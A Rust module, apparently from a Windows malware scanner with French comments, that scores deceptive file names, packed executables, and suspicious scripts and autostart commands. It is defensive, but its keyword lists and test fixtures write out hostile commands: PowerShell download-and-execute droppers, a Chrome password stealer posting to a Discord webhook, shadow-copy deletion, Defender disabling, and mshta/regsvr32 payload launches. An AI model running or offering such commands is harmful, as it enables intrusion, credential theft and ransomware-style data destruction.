//! Ce qui trahit un programme malveillant sans le connaître d'avance : un nom qui ment, un
//! contenu caché, une commande qui télécharge en douce.
//!
//! Chaque indice a un poids. Un seul suffit rarement : c'est leur addition qui alerte, et une
//! signature valide en efface la plupart.

use crate::pe::Pe;
use crate::trust::Trust;

#[derive(Clone, Debug, PartialEq)]
pub struct Clue {
    pub weight: u32,
    pub text: String,
    /// Tromperie sur le nom ou la commande : une signature valide ne l'excuse pas.
    pub trick: bool,
}

pub fn clue(weight: u32, text: impl Into<String>) -> Clue {
    Clue { weight, text: text.into(), trick: false }
}

pub fn trick(weight: u32, text: impl Into<String>) -> Clue {
    Clue { weight, text: text.into(), trick: true }
}

#[derive(Clone, Copy, Debug, PartialEq, Eq, PartialOrd, Ord)]
pub enum Level {
    /// Rien de sûr : mérite un coup d'œil.
    Check,
    Suspect,
    /// Reconnu par l'antivirus.
    Danger,
}

pub const SUSPECT: u32 = 60;
pub const CHECK: u32 = 30;

pub fn level(score: u32) -> Option<Level> {
    match score {
        SUSPECT.. => Some(Level::Suspect),
        CHECK.. => Some(Level::Check),
        _ => None,
    }
}

/// Poids total, une fois la signature prise en compte.
pub fn rate(clues: &[Clue], trust: Trust) -> u32 {
    let sum = |others: u32| clues.iter().map(|c| if c.trick { c.weight } else { c.weight * others / 10 }).sum::<u32>().min(100);
    match trust {
        // Même signé par Microsoft, un nom qui ment reste un piège : il sert à charger autre chose.
        Trust::Windows => sum(0),
        Trust::Signed => sum(3),
        _ => sum(10),
    }
}

#[derive(Clone, Copy, Debug, PartialEq, Eq)]
pub enum Sort {
    /// S'exécute tel quel.
    Program,
    Script,
    Link,
    /// Peut contenir un programme : archive, image de disque.
    Archive,
    /// Document qui peut porter du code.
    Office,
    /// Photo, musique, vidéo, texte : ne devrait jamais être un programme.
    Plain,
    Other,
}

const PROGRAMS: [&str; 15] = ["exe", "dll", "sys", "scr", "com", "pif", "cpl", "ocx", "msi", "msp", "drv", "ax", "xll", "wll", "efi"];
const SCRIPTS: [&str; 12] = ["bat", "cmd", "ps1", "psm1", "vbs", "vbe", "js", "jse", "wsf", "wsh", "hta", "sct"];
const ARCHIVES: [&str; 10] = ["zip", "rar", "7z", "iso", "img", "cab", "jar", "gz", "vhd", "vhdx"];
const OFFICE: [&str; 14] = ["doc", "docm", "dot", "dotm", "xls", "xlsm", "xlsb", "xlam", "ppt", "pptm", "ppam", "rtf", "pdf", "one"];
const PLAIN: [&str; 17] = ["jpg", "jpeg", "png", "gif", "bmp", "webp", "mp3", "mp4", "avi", "mkv", "mov", "wav", "txt", "docx", "xlsx", "pptx", "csv"];
/// Rarement légitimes quand ils arrivent par téléchargement.
pub const RARE: [&str; 8] = ["scr", "pif", "com", "hta", "jse", "vbe", "wsf", "sct"];

/// Ce qui se lance d'un double-clic.
const OPENS: [&str; 15] = ["exe", "scr", "com", "pif", "msi", "cpl", "bat", "cmd", "vbs", "vbe", "jse", "wsf", "wsh", "hta", "ps1"];

/// Extension en minuscules, sans le point.
pub fn extension(name: &str) -> String {
    name.rsplit_once('.').map_or(String::new(), |(_, e)| e.trim().to_lowercase())
}

pub fn sort(ext: &str) -> Sort {
    match ext {
        "lnk" => Sort::Link,
        e if PROGRAMS.contains(&e) => Sort::Program,
        e if SCRIPTS.contains(&e) => Sort::Script,
        e if ARCHIVES.contains(&e) => Sort::Archive,
        e if OFFICE.contains(&e) => Sort::Office,
        e if PLAIN.contains(&e) => Sort::Plain,
        _ => Sort::Other,
    }
}

/// Pièges dans le nom d'un fichier.
pub fn name(name: &str) -> Vec<Clue> {
    let mut out = Vec::new();
    if name.chars().any(|c| matches!(c, '\u{202A}'..='\u{202E}' | '\u{2066}'..='\u{2069}')) {
        out.push(trick(60, "Son nom contient un caractère invisible qui inverse l'affichage, pour cacher sa vraie extension"));
    }
    let ext = extension(name);
    // Seulement ce qui se lance d'un double-clic : un morceau de programme comme
    // « Windows.Data.Pdf.dll » ou un .js de site web portent souvent deux extensions sans tromper personne.
    if !OPENS.contains(&ext.as_str()) {
        return out;
    }
    let stem = &name[..name.len() - ext.len() - 1];
    if let Some((_, inner)) = stem.trim_end().rsplit_once('.') {
        let inner = inner.trim().to_lowercase();
        if matches!(sort(&inner), Sort::Plain | Sort::Office) || ["zip", "rar", "7z"].contains(&inner.as_str()) {
            out.push(trick(55, format!("Se fait passer pour un fichier .{inner}, alors que c'est un programme (.{ext})")));
        }
    }
    if stem.contains("      ") {
        out.push(trick(50, "De longs espaces dans son nom repoussent sa vraie extension hors de vue"));
    }
    out
}

/// Programmes de Windows dont le nom est le plus souvent volé.
const WINDOWS_NAMES: [&str; 33] = [
    "svchost", "lsass", "csrss", "winlogon", "services", "smss", "explorer", "taskhostw", "dwm", "spoolsv", "conhost", "rundll32", "wininit",
    "runtimebroker", "sihost", "ctfmon", "dllhost", "taskmgr", "regsvr32", "mshta", "wscript", "cscript", "powershell", "cmd", "userinit",
    "fontdrvhost", "searchindexer", "msmpeng", "securityhealthservice", "wuauclt", "audiodg", "wmiprvse", "lsm",
];
/// Ceux qu'on imite à une lettre près.
const IMITATED: [&str; 14] = [
    "svchost", "lsass", "csrss", "winlogon", "explorer", "rundll32", "spoolsv", "taskhostw", "conhost", "dllhost", "wininit", "runtimebroker", "msmpeng", "smss",
];

/// Ramène les lettres qui se ressemblent à une seule : 0 et o, 1, i et l, « rn » et m.
fn lookalike(name: &str) -> String {
    name.replace("rn", "m").replace("vv", "w").chars().map(|c| match c {
        '0' => 'o',
        '1' | 'i' | '|' => 'l',
        '5' => 's',
        c => c,
    }).collect()
}

/// Une seule faute de frappe d'écart : lettre en trop, en moins, changée ou inversée.
fn one_typo(a: &str, b: &str) -> bool {
    let (a, b): (Vec<char>, Vec<char>) = (a.chars().collect(), b.chars().collect());
    let (short, long) = if a.len() <= b.len() { (&a, &b) } else { (&b, &a) };
    let start = short.iter().zip(long.iter()).take_while(|(x, y)| x == y).count();
    match long.len() - short.len() {
        0 if start == short.len() => false,
        0 => short[start + 1..] == long[start + 1..] || (start + 1 < short.len() && short[start] == long[start + 1] && short[start + 1] == long[start] && short[start + 2..] == long[start + 2..]),
        1 => short[start..] == long[start + 1..],
        _ => false,
    }
}

/// Un programme qui porte le nom d'une pièce de Windows, ou presque. À n'appeler que pour un
/// fichier rangé hors de Windows et que Microsoft n'a pas signé.
pub fn masquerade(name: &str) -> Option<Clue> {
    let (stem, ext) = name.rsplit_once('.')?;
    if !ext.eq_ignore_ascii_case("exe") {
        return None;
    }
    let stem = stem.to_lowercase();
    if WINDOWS_NAMES.contains(&stem.as_str()) {
        return Some(trick(60, format!("Porte le nom d'un programme de Windows ({stem}.exe), mais n'est pas rangé dans Windows et Microsoft ne l'a pas signé")));
    }
    let like = lookalike(&stem);
    IMITATED.iter().find(|real| like == lookalike(real) || (real.len() >= 7 && one_typo(&stem, real))).map(|real| trick(55, format!("Son nom imite « {real}.exe », un programme de Windows")))
}

/// Ce qu'un programme laisse voir sans être lancé.
pub fn program(pe: &Pe, size: u64) -> Vec<Clue> {
    let mut out = Vec::new();
    if pe.inflated(size) {
        out.push(clue(45, format!("Gonflé avec du vide jusqu'à {} : une astuce pour dépasser la taille que les antivirus acceptent d'analyser", crate::format::size(size))));
    }
    if let Some(how) = pe.packed() {
        out.push(clue(20, format!("Son contenu est compressé ou chiffré ({how}) : impossible de voir ce qu'il fait sans le lancer")));
    }
    if pe.injects() {
        out.push(clue(12, "Sait écrire dans la mémoire d'autres programmes"));
    }
    if pe.listens_to_keys() {
        out.push(clue(12, "Sait écouter le clavier, même quand il n'a pas la main"));
    }
    out
}

/// Minuscules, sans les signes qui servent à couper un mot pour le cacher, espaces réduits à un seul.
fn tidy(text: &str) -> String {
    let mut out = String::with_capacity(text.len());
    let mut space = false;
    for c in text.chars().filter(|c| !matches!(c, '^' | '`' | '\0' | '\u{FEFF}')) {
        let c = if c.is_whitespace() { ' ' } else { c };
        if c == ' ' && space {
            continue;
        }
        space = c == ' ';
        out.extend(c.to_lowercase());
    }
    out
}

fn base64(text: &str) -> Option<Vec<u8>> {
    let mut out = Vec::with_capacity(text.len() * 3 / 4);
    let (mut bits, mut count) = (0u32, 0);
    for c in text.bytes().filter(|c| *c != b'=') {
        let v = match c {
            b'A'..=b'Z' => c - b'A',
            b'a'..=b'z' => c - b'a' + 26,
            b'0'..=b'9' => c - b'0' + 52,
            b'+' | b'-' => 62,
            b'/' | b'_' => 63,
            _ => return None,
        };
        bits = bits << 6 | v as u32;
        count += 6;
        if count >= 8 {
            count -= 8;
            out.push((bits >> count) as u8);
        }
    }
    Some(out)
}

/// Texte caché dans un long mot en base64, s'il se lit une fois décodé.
fn hidden_text(word: &str) -> Option<String> {
    let word = word.trim_matches(|c: char| matches!(c, '"' | '\'' | '(' | ')' | ';' | ','));
    if word.len() < 40 {
        return None;
    }
    let bytes = base64(word)?;
    // PowerShell code ses commandes sur deux octets par lettre.
    let wide = bytes.len() >= 2 && bytes.iter().skip(1).step_by(2).filter(|b| **b == 0).count() * 2 >= bytes.len() * 9 / 10;
    let text = if wide { String::from_utf16_lossy(&bytes.chunks_exact(2).map(|c| u16::from_le_bytes([c[0], c[1]])).collect::<Vec<_>>()) } else { String::from_utf8(bytes).ok()? };
    let readable = text.chars().filter(|c| c.is_ascii_graphic() || c.is_whitespace()).count();
    (text.len() >= 16 && readable * 10 >= text.chars().count() * 9).then_some(text)
}

fn any(text: &str, words: &[&str]) -> bool {
    words.iter().any(|w| text.contains(w))
}

/// Adresse internet faite de chiffres : pas de nom de site, donc rien de vérifiable.
fn bare_address(text: &str) -> bool {
    text.match_indices("://").any(|(i, _)| {
        let host: &str = text[i + 3..].split(['/', ':', '"', '\'', ' ']).next().unwrap_or("");
        host.split('.').count() == 4 && host.split('.').all(|p| !p.is_empty() && p.len() <= 3 && p.bytes().all(|b| b.is_ascii_digit()))
    })
}

const DOWNLOADS: [&str; 17] = [
    "downloadstring", "downloadfile", "downloaddata", "invoke-webrequest", "iwr ", "invoke-restmethod", "irm ", "start-bitstransfer", "bitsadmin", "net.webclient",
    "msxml2.xmlhttp", "msxml2.serverxmlhttp", "winhttp.winhttprequest", "urldownloadtofile", "-urlcache", "curl ", "curl.exe",
];
const IN_MEMORY: [&str; 7] = ["iex", "invoke-expression", "reflection.assembly", "frombase64string", "scriptblock]::create", "invoke-command", ".invoke("];
const STAYS: [&str; 9] = [r"currentversion\run", "schtasks /create", "schtasks.exe /create", "register-scheduledtask", "new-scheduledtask", r"\start menu\programs\startup", "sc create", "new-service", r"winlogon\shell"];

/// Indices dans le texte d'un script, ou dans les arguments d'une commande.
pub fn script(text: &str) -> Vec<Clue> {
    script_at(text, true)
}

fn script_at(text: &str, deeper: bool) -> Vec<Clue> {
    let t = tidy(text);
    let words: Vec<&str> = t.split(' ').collect();
    let mut out = Vec::new();
    // Des commandes qui s'en prennent aux protections.
    if any(&t, &["disablerealtimemonitoring", "disableantispyware", "disablebehaviormonitoring", "disableioavprotection", "stop windefend", "delete windefend", "-removedefinitions"])
        || (t.contains("set-mppreference") && t.contains("disable"))
    {
        out.push(trick(50, "Cherche à couper l'antivirus de Windows"));
    } else if t.contains("add-mppreference") && t.contains("exclusion") {
        out.push(clue(35, "Ajoute une exception à l'antivirus, pour qu'il ne regarde plus un dossier ou un programme"));
    }
    if (t.contains("vssadmin") && t.contains("delete shadows")) || t.contains("shadowcopy delete") || t.contains("wbadmin delete") || (t.contains("bcdedit") && t.contains("recoveryenabled no")) {
        out.push(trick(55, "Efface les sauvegardes de Windows : c'est ce que fait un rançongiciel avant de bloquer les fichiers"));
    }
    if (t.contains("netsh") && t.contains("firewall") && (t.contains("state off") || t.contains("opmode disable"))) || t.contains("set-netfirewallprofile -enabled false") {
        out.push(clue(35, "Coupe le pare-feu de Windows"));
    }
    if any(&t, &["disabletaskmgr", "disableregistrytools", "disablecmd"]) {
        out.push(clue(40, "Bloque le Gestionnaire des tâches ou l'éditeur du registre, pour empêcher de l'arrêter"));
    }
    if t.contains("wevtutil cl") || t.contains("clear-eventlog") {
        out.push(clue(30, "Efface les journaux de Windows"));
    }
    if any(&t, &["login data", "cookies.sqlite", "logins.json", "wallet.dat"]) && any(&t, &["discord.com/api/webhooks", "discordapp.com/api/webhooks", "api.telegram.org/bot"]) {
        out.push(trick(60, "Lit les mots de passe enregistrés dans les navigateurs et les envoie ailleurs"));
    }
    // Télécharger, exécuter sans rien poser sur le disque, cacher la fenêtre, s'installer.
    let downloads = any(&t, &DOWNLOADS);
    let in_memory = any(&t, &IN_MEMORY);
    let prefix = |word: &str, full: &str, least: usize| word.len() >= least && full.starts_with(word);
    let hides = words.windows(2).any(|w| prefix(w[0], "-windowstyle", 2) && (w[1].starts_with('h') || w[1] == "1"))
        || any(&t, &["windowstyle=hidden", "vbhide", "createnowindow", "--headless"])
        || (t.contains("wscript.shell") && (t.contains(", 0") || t.contains(",0")));
    let encoded = words.windows(2).any(|w| (prefix(w[0], "-encodedcommand", 2) || w[0] == "-ec") && w[1].trim_matches('"').len() >= 20);
    if downloads && in_memory {
        out.push(clue(25, "Télécharge du code sur internet et l'exécute aussitôt, sans rien enregistrer"));
    }
    if encoded {
        out.push(clue(20, "Lance une commande codée, illisible à l'œil"));
    }
    if hides && (downloads || encoded || in_memory) {
        out.push(clue(30, "Fait tout ça en cachant sa fenêtre"));
    }
    if any(&t, &STAYS) && (downloads || encoded) {
        out.push(clue(20, "S'installe pour revenir à chaque démarrage"));
    }
    if bare_address(&t) && (downloads || in_memory) {
        out.push(clue(20, "Va chercher son contenu à une adresse faite de chiffres, sans nom de site"));
    }
    if t.matches("[char]").count() + t.matches("chr(").count() + t.matches("chrw(").count() >= 20 || t.matches("fromcharcode").count() >= 8 {
        out.push(clue(25, "Son texte est écrit lettre par lettre pour être illisible"));
    }
    // Ce qui est caché dans un mot codé se juge comme le reste, une seule fois.
    if deeper {
        let quotes = |c: char| c.is_whitespace() || matches!(c, '"' | '\'' | '(' | ')');
        for inner in text.split(quotes).filter_map(hidden_text).take(4) {
            for c in script_at(&inner, false) {
                if !out.iter().any(|o| o.text == c.text) {
                    out.push(c);
                }
            }
        }
    }
    out
}

/// Sépare une ligne de commande : le programme, puis ses arguments.
pub fn split_command(command: &str) -> (String, String) {
    let c = command.trim();
    if let Some(rest) = c.strip_prefix('"') {
        let (program, args) = rest.split_once('"').unwrap_or((rest, ""));
        return (program.to_owned(), args.trim().to_owned());
    }
    // Un simple nom d'outil s'arrête au premier espace.
    let first = c.split(' ').next().unwrap_or(c);
    if !first.contains(['\\', '/']) {
        return (first.to_owned(), c[first.len()..].trim().to_owned());
    }
    let low = c.to_lowercase();
    // Un chemin sans guillemets peut contenir des espaces : il s'arrête à son extension.
    let end = [".exe", ".com", ".bat", ".cmd", ".scr"].iter().filter_map(|e| low.match_indices(e).map(|(i, _)| i + e.len()).find(|&i| low[i..].chars().next().is_none_or(|n| n == ' ' || n == '"' || n == ','))).min();
    match end.or_else(|| c.find(' ')) {
        Some(i) if c.is_char_boundary(i) => (c[..i].to_owned(), c[i..].trim().to_owned()),
        _ => (c.to_owned(), String::new()),
    }
}

/// Nom court d'un programme : « C:\Windows\System32\CMD.EXE » → « cmd ».
pub fn tool(program: &str) -> String {
    let name = program.rsplit(['\\', '/']).next().unwrap_or(program).to_lowercase();
    name.strip_suffix(".exe").unwrap_or(&name).to_owned()
}

/// Dossiers où n'importe quel programme peut écrire sans demander.
pub fn loose(text: &str) -> bool {
    let t = text.to_lowercase();
    any(&t, &[r"\appdata\", r"\temp\", r"\tmp\", r"\users\public\", r"\downloads\", "$recycle.bin", "%temp%", "%tmp%", "%appdata%", "%localappdata%", "%public%"])
}

/// Indices dans une commande lancée toute seule : démarrage, tâche planifiée, service, raccourci.
pub fn command(command: &str) -> Vec<Clue> {
    let (program, args) = split_command(command);
    let (tool, a) = (tool(&program), tidy(&args));
    let web = a.contains("http://") || a.contains("https://") || a.contains("ftp://") || a.contains("\\\\");
    let mut out = Vec::new();
    match tool.as_str() {
        "powershell" | "pwsh" | "cmd" | "conhost" | "forfiles" | "wmic" | "schtasks" => {
            out = script(&args);
            // « cmd /c mshta … » : la commande cachée derrière se juge aussi.
            if let Some((_, inner)) = a.split_once("/c ").or_else(|| a.split_once("/k ")).or_else(|| a.split_once("--headless ")).or_else(|| a.split_once("start /min ")).or_else(|| a.split_once("start /b ")) {
                let inner = inner.trim_start_matches("start ").trim_start_matches("/min ").trim_start_matches("/b ").trim_start_matches("\"\" ");
                if !inner.is_empty() && inner != a {
                    for c in self::command(inner) {
                        if !out.iter().any(|o| o.text == c.text) {
                            out.push(c);
                        }
                    }
                }
            }
        }
        "mshta" => {
            if web || a.contains("javascript:") || a.contains("vbscript:") {
                out.push(trick(65, "Exécute du code venu d'internet à travers un outil de Windows (mshta), pour passer inaperçu"));
            } else if loose(&a) {
                out.push(clue(40, "Lance une page-programme (.hta) rangée dans un dossier temporaire"));
            }
        }
        "rundll32" => {
            if a.contains("javascript:") || a.contains("vbscript:") || a.contains("mshtml") {
                out.push(trick(65, "Exécute du code caché à travers un outil de Windows (rundll32)"));
            } else if loose(&a) {
                out.push(clue(35, "Charge un morceau de programme rangé dans un dossier que n'importe qui peut modifier"));
            }
        }
        "regsvr32" => {
            if a.contains("scrobj") || a.contains("/i:http") || (a.contains("/i:") && web) {
                out.push(trick(65, "Exécute du code venu d'internet à travers un outil de Windows (regsvr32)"));
            } else if loose(&a) {
                out.push(clue(35, "Charge un morceau de programme rangé dans un dossier que n'importe qui peut modifier"));
            }
        }
        "wscript" | "cscript" => {
            if a.contains("//e:") {
                out.push(trick(45, "Exécute comme un script un fichier qui n'en porte pas l'extension"));
            }
            if loose(&a) {
                out.push(clue(35, "Lance un script rangé dans un dossier temporaire"));
            }
        }
        "certutil" if a.contains("urlcache") || a.contains("-decode") || a.contains("/decode") => {
            out.push(clue(45, "Détourne un outil de Windows (certutil) pour télécharger ou décoder un fichier"));
        }
        "bitsadmin" if a.contains("/transfer") || a.contains("/addfile") => {
            out.push(clue(40, "Télécharge un fichier en arrière-plan avec un outil de Windows (bitsadmin)"));
        }
        "msiexec" if web => out.push(clue(50, "Installe un programme pris directement sur internet, sans rien montrer")),
        _ => {}
    }
    out
}

#[cfg(test)]
mod tests {
    use super::*;

    fn weight(clues: &[Clue]) -> u32 {
        rate(clues, Trust::Unsigned)
    }

    /// Code un texte comme PowerShell l'attend après « -enc ».
    fn encode(text: &str) -> String {
        const LETTERS: &[u8] = b"ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789+/";
        let bytes: Vec<u8> = text.encode_utf16().flat_map(|c| c.to_le_bytes()).collect();
        let mut out = String::new();
        for chunk in bytes.chunks(3) {
            let n = (chunk[0] as u32) << 16 | (*chunk.get(1).unwrap_or(&0) as u32) << 8 | *chunk.get(2).unwrap_or(&0) as u32;
            for i in 0..4 {
                out.push(if i <= chunk.len() { LETTERS[(n >> (18 - 6 * i) & 63) as usize] as char } else { '=' });
            }
        }
        out
    }

    #[test]
    fn names_that_lie() {
        assert_eq!(weight(&name("facture.pdf.exe")), 55);
        assert_eq!(weight(&name("Photo de vacances.JPG.scr")), 55);
        assert_eq!(weight(&name("notes.txt.vbs")), 55);
        assert_eq!(weight(&name("archive.zip.exe")), 55);
        assert!(weight(&name("rapport\u{202E}fdp.exe")) >= 60);
        assert!(weight(&name("releve.pdf            .exe")) >= 100);
        for honest in ["setup.exe", "archive.tar.gz", "jquery.min.js", "logo.png.js", "Mon CV.pdf.lnk", "photo.jpg", "v1.2.3.exe", "node.exe", "a.b.c.dll", "rapport.final.pdf", ".exe", "sans extension", "Windows.Data.Pdf.dll", "Outil.Csv.sys"] {
            assert!(name(honest).is_empty(), "{honest}");
        }
        // Un nom qui ment reste un piège même signé.
        assert_eq!(rate(&name("facture.pdf.exe"), Trust::Windows), 55);
        assert_eq!(rate(&name("facture.pdf.exe"), Trust::Signed), 55);
        assert_eq!((extension("A.TXT "), extension("rien"), sort("lnk"), sort("exe"), sort("ps1"), sort("zip"), sort("docm"), sort("png"), sort("")), ("txt".into(), String::new(), Sort::Link, Sort::Program, Sort::Script, Sort::Archive, Sort::Office, Sort::Plain, Sort::Other));
    }

    #[test]
    fn names_stolen_from_windows() {
        for stolen in ["svchost.exe", "SVCHOST.EXE", "lsass.exe", "taskhostw.exe", "RuntimeBroker.exe", "cmd.exe"] {
            assert_eq!(masquerade(stolen).map(|c| c.weight), Some(60), "{stolen}");
        }
        for near in ["svch0st.exe", "scvhost.exe", "svhost.exe", "svchosts.exe", "Isass.exe", "1sass.exe", "csrss5.exe".replace("5.", ".").replace("csrss", "c5rss").as_str(), "expl0rer.exe", "exp1orer.exe", "explorrer.exe", "rundII32.exe", "winIogon.exe", "conhosts.exe", "smss5.exe".replace("5.", ".").replace("smss", "sms5").as_str()] {
            let c = masquerade(near);
            assert_eq!(c.as_ref().map(|c| (c.weight, c.trick)), Some((55, true)), "{near}");
        }
        for honest in ["explorateur.exe", "service.exe", "comhost.dll", "svchost.dll", "host.exe", "chrome.exe", "gestionnaire.exe", "optimiseur.exe", "explorer++.exe", "iexplore.exe", "launcher.exe", "console.exe", "winlog.exe", "cmder.exe", "sass.exe", "dll.exe", "taskhost"] {
            assert_eq!(masquerade(honest), None, "{honest}");
        }
        assert!(one_typo("abc", "abd") && one_typo("abc", "ab") && one_typo("abc", "acb") && one_typo("abc", "xabc") && !one_typo("abc", "abc") && !one_typo("abc", "cba") && !one_typo("abc", "abcde"));
    }

    #[test]
    fn scripts_that_hide_what_they_do() {
        let dropper = "powershell -NoP -W Hidden -c \"IEX (New-Object Net.WebClient).DownloadString('http://203.0.113.7/a.ps1')\"";
        assert!(weight(&script(dropper)) >= 75, "{:?}", script(dropper));
        // La même chose, coupée par des signes pour tromper une recherche simple.
        assert!(weight(&script("po^wer^shell -w hidden i`ex (iwr http://exemple.test/a)")) >= 55);
        let killer = "Set-MpPreference -DisableRealtimeMonitoring $true\nvssadmin delete shadows /all /quiet";
        let found = script(killer);
        assert!(weight(&found) >= 100 && found.iter().all(|c| c.trick), "{found:?}");
        assert_eq!(weight(&script("Add-MpPreference -ExclusionPath C:\\jeux")), 35);
        assert_eq!(weight(&script("netsh advfirewall set allprofiles state off")), 35);
        assert_eq!(weight(&script("reg add HKCU\\...\\Policies\\System /v DisableTaskMgr /t REG_DWORD /d 1")), 40);
        // Le code est caché dans un mot codé : il est décodé puis jugé.
        let secret = format!("powershell.exe -WindowStyle hidden -EncodedCommand {}", encode("IEX (New-Object Net.WebClient).DownloadString('http://198.51.100.9/x')"));
        let found = script(&secret);
        assert!(weight(&found) >= 95 && found.iter().any(|c| c.text.contains("adresse faite de chiffres")), "{found:?}");
        let stealer = "$p = \"$env:LOCALAPPDATA\\Google\\Chrome\\User Data\\Default\\Login Data\"; irm https://discord.com/api/webhooks/1/abc -Method Post -InFile $p";
        assert!(weight(&script(stealer)) >= 60);
        let unreadable = (0..30).map(|i| format!("[char]{}", 65 + i)).collect::<Vec<_>>().join("+");
        assert_eq!(weight(&script(&unreadable)), 25);
        // Ce que font les scripts honnêtes ne doit pas alerter tout seul.
        for honest in [
            "@echo off\necho Bonjour\npause",
            "powershell -WindowStyle Hidden -ExecutionPolicy Bypass -File C:\\outils\\sauvegarde.ps1",
            "Set-ExecutionPolicy Bypass -Scope Process -Force; iex ((New-Object System.Net.WebClient).DownloadString('https://exemple.test/install.ps1'))",
            "curl -L https://exemple.test/outil.zip -o outil.zip\ntar -xf outil.zip",
            "Invoke-WebRequest https://exemple.test/a.zip -OutFile a.zip",
            "schtasks /create /tn Sauvegarde /tr C:\\outils\\sauvegarde.bat /sc daily",
            "Get-MpPreference | Select ExclusionPath",
            "npm install && npm run build",
        ] {
            assert!(weight(&script(honest)) < CHECK, "{honest} {:?}", script(honest));
        }
        assert_eq!(hidden_text("trop court"), None);
        assert_eq!(hidden_text(&encode("Write-Host 'bonjour tout le monde'")).as_deref(), Some("Write-Host 'bonjour tout le monde'"));
        assert_eq!(hidden_text("AAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAA"), None);
    }

    #[test]
    fn commands_that_launch_themselves() {
        let bad = [
            "mshta http://exemple.test/x.hta",
            "mshta.exe vbscript:Execute(\"CreateObject(\"\"WScript.Shell\"\").Run \"\"calc\"\"\")",
            "C:\\Windows\\System32\\rundll32.exe javascript:\"\\..\\mshtml,RunHTMLApplication \";alert(1)",
            "regsvr32 /s /n /u /i:http://exemple.test/a.sct scrobj.dll",
            "cmd.exe /c start /min mshta https://exemple.test/a",
            "\"C:\\Windows\\System32\\cmd.exe\" /c powershell -w hidden -c \"iex (irm http://203.0.113.7/a)\"",
        ];
        for c in bad {
            assert!(weight(&command(c)) >= SUSPECT, "{c} {:?}", command(c));
        }
        let odd = [
            "wscript.exe \"C:\\Users\\moi\\AppData\\Local\\Temp\\a.vbs\"",
            "rundll32.exe C:\\Users\\Public\\x.dll,Start",
            "certutil -urlcache -split -f http://exemple.test/a.exe a.exe",
            "bitsadmin /transfer job https://exemple.test/a.exe C:\\a.exe",
            "msiexec /q /i https://exemple.test/a.msi",
            "wscript //e:jscript C:\\outils\\photo.jpg",
        ];
        for c in odd {
            let w = weight(&command(c));
            assert!((CHECK..=75).contains(&w), "{c} {w}");
        }
        for honest in [
            "\"C:\\Program Files\\App\\app.exe\" --minimized",
            "C:\\Program Files\\Sans Guillemets\\app.exe /tray",
            "C:\\Windows\\System32\\rundll32.exe shell32.dll,Control_RunDLL",
            "rundll32.exe \"C:\\Program Files\\Pilote\\aide.dll\",Entree",
            "wscript.exe \"C:\\Program Files\\App\\lance.vbs\"",
            "cmd /c start \"\" \"C:\\Program Files\\App\\app.exe\"",
            "powershell -WindowStyle Hidden -File C:\\outils\\tache.ps1",
            "regsvr32 /s C:\\Windows\\System32\\quartz.dll",
            "msiexec /i C:\\installeurs\\app.msi",
            "certutil -hashfile a.iso SHA256",
            "",
        ] {
            assert_eq!(weight(&command(honest)), 0, "{honest} {:?}", command(honest));
        }
        assert_eq!(split_command("\"C:\\a b\\c.exe\" -x \"y z\""), ("C:\\a b\\c.exe".into(), "-x \"y z\"".into()));
        assert_eq!(split_command("C:\\a b\\c.exe -x"), ("C:\\a b\\c.exe".into(), "-x".into()));
        assert_eq!(split_command("C:\\a.exe.config\\c.exe -x"), ("C:\\a.exe.config\\c.exe".into(), "-x".into()));
        assert_eq!(split_command("outil arg"), ("outil".into(), "arg".into()));
        assert_eq!(split_command("  seul  "), ("seul".into(), String::new()));
        assert_eq!((tool("C:\\Windows\\System32\\CMD.EXE"), tool("pwsh"), tool("a/b/Outil.exe")), ("cmd".into(), "pwsh".into(), "outil".into()));
        assert!(loose("C:\\Users\\x\\AppData\\Roaming\\a.exe") && loose("%TEMP%\\a.exe") && !loose("C:\\Program Files\\a.exe"));
    }

    #[test]
    fn a_signature_weighs_on_the_total() {
        let found = [clue(40, "a"), clue(20, "b"), trick(55, "c")];
        assert_eq!((rate(&found, Trust::Unsigned), rate(&found, Trust::Broken), rate(&found, Trust::Unknown)), (100, 100, 100));
        assert_eq!((rate(&found, Trust::Signed), rate(&found, Trust::Windows)), (55 + 12 + 6, 55));
        assert_eq!((level(0), level(29), level(30), level(59), level(60), level(100)), (None, None, Some(Level::Check), Some(Level::Check), Some(Level::Suspect), Some(Level::Suspect)));
        assert!(Level::Danger > Level::Suspect && Level::Suspect > Level::Check);
        // Un programme compressé, seul, ne suffit pas à alerter.
        let upx = crate::pe::tests::build(&[("UPX0", vec![0; 600], true), ("UPX1", crate::pe::tests::noise(40_000, 1), true)], &[("KERNEL32.dll", &["LoadLibraryA", "GetProcAddress"])], false);
        let found = program(&crate::pe::parse(&upx, upx.len() as u64).unwrap(), upx.len() as u64);
        assert!(found.len() == 1 && weight(&found) < CHECK && found[0].text.contains("UPX"));
        let plain = crate::pe::tests::plain();
        assert!(program(&crate::pe::parse(&plain, plain.len() as u64).unwrap(), plain.len() as u64).is_empty());
    }
}
